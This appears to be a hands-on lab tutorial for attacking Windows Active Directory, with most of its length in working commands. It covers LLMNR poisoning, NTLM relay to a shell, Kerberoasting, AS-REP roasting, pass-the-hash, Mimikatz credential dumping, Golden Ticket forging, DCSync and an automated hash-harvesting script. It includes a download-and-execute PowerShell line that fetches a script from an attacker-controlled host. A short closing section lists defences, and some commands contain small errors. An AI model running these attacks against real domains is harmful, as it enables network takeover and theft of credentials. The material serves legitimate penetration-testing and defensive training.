# Windows & Active Directory Hacking — Lab

## Overview

Active Directory is the backbone of enterprise Windows networks. Attacking it is how real breaches spread from one workstation to the entire domain. All labs on your **own domain lab**.

---

## 1. Set Up a Domain Lab

### Requirements
- Windows Server 2019/2022 VM (Domain Controller)
- Windows 10/11 VM (Domain-joined workstation)
- Your Linux laptop as attacker

### Quick Lab with Automated Scripts

```powershell
# On Domain Controller (run as Administrator)
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools
Install-ADDSForest -DomainName "lab.local" -SafeModeAdministratorPassword (ConvertTo-SecureString "Passw0rd!" -AsPlainText -Force)
Restart-Computer

# Create vulnerable users
New-ADUser -Name "sqladmin" -AccountPassword (ConvertTo-SecureString "SQLadmin123!" -AsPlainText -Force) -Enabled $true
New-ADUser -Name "svc_backup" -AccountPassword (ConvertTo-SecureString "Backup123!" -AsPlainText -Force) -Enabled $true
New-ADUser -Name "jane_admin" -AccountPassword (ConvertTo-SecureString "Admin2024!" -AsPlainText -Force) -Enabled $true
Add-ADGroupMember "Domain Admins" -Members "jane_admin"
```

---

## 2. Initial Enumeration

### From Linux (using Impacket)

```bash
# Install Impacket
git clone https://github.com/fortra/impacket.git
cd impacket
pip install .

# Enumerate users
GetADUsers.py -all lab.local/john:Password1@DC_IP -dc-ip DC_IP

# Enumerate domain info
enum4linux-ng -A DC_IP

# BloodHound collector (run on Windows target)
# Or from Linux:
bloodhound-python -d lab.local -u john -p Password1 -dc DC_IP -c All
```

### From Windows (post-exploitation)

```powershell
# Basic info
whoami
whoami /groups
whoami /priv
net user /domain
net group "Domain Admins" /domain
net group "Domain Computers" /domain

# PowerShell 
Get-ADUser -Filter * -Properties *
Get-ADGroup -Filter * 
Get-ADComputer -Filter *

# PowerView (download and import)
IEX (New-Object Net.WebClient).DownloadString('http://YOUR_IP/PowerView.ps1')
Get-NetUser | select samaccountname,description
Get-NetGroup -GroupName "Domain Admins"
Find-LocalAdminAccess
```

---

## 3. LLMNR/NBT-NS Poisoning (Responder)

When a Windows machine tries to resolve a hostname and DNS fails, it broadcasts via LLMNR/NBT-NS. Responder poisons these requests and captures NetNTLM hashes.

```bash
# Install Responder
git clone https://github.com/lgandx/Responder.git
cd Responder

# Run Responder
sudo ./Responder.py -I eth0 -rdwv
```

When a target mistypes a SMB path or tries to resolve a non-existent host, Responder captures the hash.

### Crack the hash

```bash
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
```

---

## 4. SMB Relay Attack

Instead of cracking, relay the captured hash to another machine.

```bash
# On attacker machine — disable SMB and HTTP in Responder config
# Edit Responder.conf:
# SMB = Off
# HTTP = Off

# Start relay
sudo ./ntlmrelayx.py -tf targets.txt -smb2support
```

When a hash is captured, it's relayed to the target. If the target has admin shares enabled, you get a shell:

```bash
sudo ./ntlmrelayx.py -tf targets.txt -smb2support -i
# Then nc 127.0.0.1 11000 for a shell
```

---

## 5. Kerberoasting

Extract service account hashes from Kerberos TGS tickets. Service accounts often have high privileges and weak passwords.

### From Linux

```bash
# Request TGS tickets for all SPN accounts
GetUserSPNs.py lab.local/john:Password1 -dc-ip DC_IP -request

# Save output to hash.txt, then crack
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt
```

### From Windows

```powershell
# Using Rubeus
Rubeus.exe kerberoast /outfile:hashes.txt

# Using PowerShell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "HTTP/sqlserver.lab.local"
```

---

## 6. AS-REP Roasting

Find users without Kerberos pre-authentication required — their hashes can be grabbed offline.

```bash
# From Linux
GetNPUsers.py lab.local/ -dc-ip DC_IP -usersfile users.txt -format hashcat

# Crack
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```

---

## 7. Pass-the-Hash (PtH)

With NTLM hash (not the password), authenticate to other machines.

```bash
# Using Impacket's psexec
psexec.py lab.local/administrator@TARGET_IP -hashes LMHASH:NTHASH

# Using wmiexec (less noisy)
wmic.py lab.local/administrator@TARGET_IP -hashes LMHASH:NTHASH

# Using smbexec
smbexec.py lab.local/administrator@TARGET_IP -hashes LMHASH:NTHASH
```

### From Windows (Mimikatz)

```cmd
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
# Copy NTLM hash
sekurlsa::pth /user:administrator /domain:lab.local /ntlm:HASH /run:cmd.exe
```

---

## 8. Golden Ticket Attack

If you get the KRBTGT hash (Domain Controller compromise), you can forge a ticket granting access to ANY resource.

```bash
# Dump KRBTGT hash (requires DA on DC)
impacket-secretsdump lab.local/administrator:Password1@DC_IP

# Forge Golden Ticket
ticketer.py -nthash KRBTGT_NTHASH -domain-sid DOMAIN_SID -domain lab.local -user-id 500 Administrator
export KRB5CCNAME=Administrator.ccache

# Access any resource
psexec.py lab.local/administrator@TARGET_IP -k -no-pass
```

### From Windows (Mimikatz)

```cmd
mimikatz.exe
privilege::debug
lsadump::lsa /patch  # Get KRBTGT hash
kerberos::golden /user:Administrator /domain:lab.local /sid:S-1-5-21-XXX /krbtgt:HASH /id:500 /ptt
misc::cmd
# Now access any machine
```

---

## 9. DCSync Attack

Replicate domain credentials from the Domain Controller without executing code on it.

```bash
impacket-secretsdump -just-dc lab.local/administrator:Password1@DC_IP

# Dump specific account
impacket-secretsdump -just-dc-user krbtgt lab.local/administrator:Password1@DC_IP
```

---

## 10. BloodHound — Map the Domain

BloodHound finds attack paths: which users can reach which machines, group memberships, ACL abuses.

```bash
# Collect data
bloodhound-python -d lab.local -u john -p Password1 -dc DC_IP -c All -ns DC_IP

# Start BloodHound (requires Neo4j)
sudo apt install -y neo4j
sudo systemctl start neo4j
# Default creds: neo4j/neo4j

# Install BloodHound
wget https://github.com/BloodHoundAD/BloodHound/releases/latest/download/BloodHound-linux-x64.zip
./BloodHound --no-sandbox

# Import the JSON files
# Use queries like:
# - Find all Domain Admins
# - Shortest path to Domain Admin
# - Find computers where user has admin rights
# - Find kerberoastable accounts
```

---

## 11. Full Lab Script

```bash
#!/bin/bash
# AD hacking lab - run against your own domain

DC=$1
USER=$2
PASS=$3

if [ -z "$DC" ]; then
    echo "Usage: $0 DC_IP username password"
    exit 1
fi

echo "========================================="
echo "Active Directory Lab"
echo "DC: $DC | User: $USER"
echo "========================================="

# 1. Basic enum
echo ""
echo "[1] Domain users:"
GetADUsers.py "$USER:$PASS@$DC" -dc-ip $DC -all 2>/dev/null

# 2. Kerberoast
echo ""
echo "[2] Kerberoasting:"
GetUserSPNs.py "$USER:$PASS@$DC" -dc-ip $DC -request -outputfile kerb_hashes.txt 2>/dev/null

# 3. AS-REP roast
echo ""
echo "[3] AS-REP roasting:"
users=$(GetADUsers.py "$USER:$PASS@$DC" -dc-ip $DC -all 2>/dev/null | grep -v "\[" | awk '{print $1}' | tail -n +3)
echo "$users" > /tmp/users.txt
GetNPUsers.py "$USER:$PASS@$DC" -dc-ip $DC -usersfile /tmp/users.txt -format hashcat -outputfile asrep_hashes.txt 2>/dev/null

# 4. BloodHound
echo ""
echo "[4] BloodHound data:"
bloodhound-python -d $(echo $DC | cut -d. -f1) -u $USER -p $PASS -dc $DC -c All -ns $DC 2>/dev/null

echo ""
echo "[+] Done. Check kerb_hashes.txt and asrep_hashes.txt for cracking."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `Impacket` | AD protocol suite (Kerberos, SMB, LDAP, etc.) |
| `Responder` | LLMNR/NBT-NS/mDNS poisoning |
| `BloodHound` | Attack path visualization |
| `Mimikatz` | Credential dumping, Golden Ticket, Pass-the-Hash |
| `Rubeus` | Kerberos interaction (roasting, ticket management) |
| `CrackMapExec` | Post-exploitation Swiss Army knife |
| `enum4linux-ng` | SMB/LDAP enumeration |

---

## Defense Notes

- **Enable SMB signing** — prevents SMB relay
- **Disable LLMNR/NBT-NS** via Group Policy
- **Use Managed Service Accounts (gMSA)** — automatic password rotation
- **Deploy LAPS** — unique local admin passwords per machine
- **Enable Kerberos armoring** — prevents AS-REP roasting
- **Audit Kerberos delegation** — prevents ticket abuse
- **Monitor Event ID 4769** — Kerberoasting attempts
- After the lab: run BloodHound against your own domain and see your attack surface
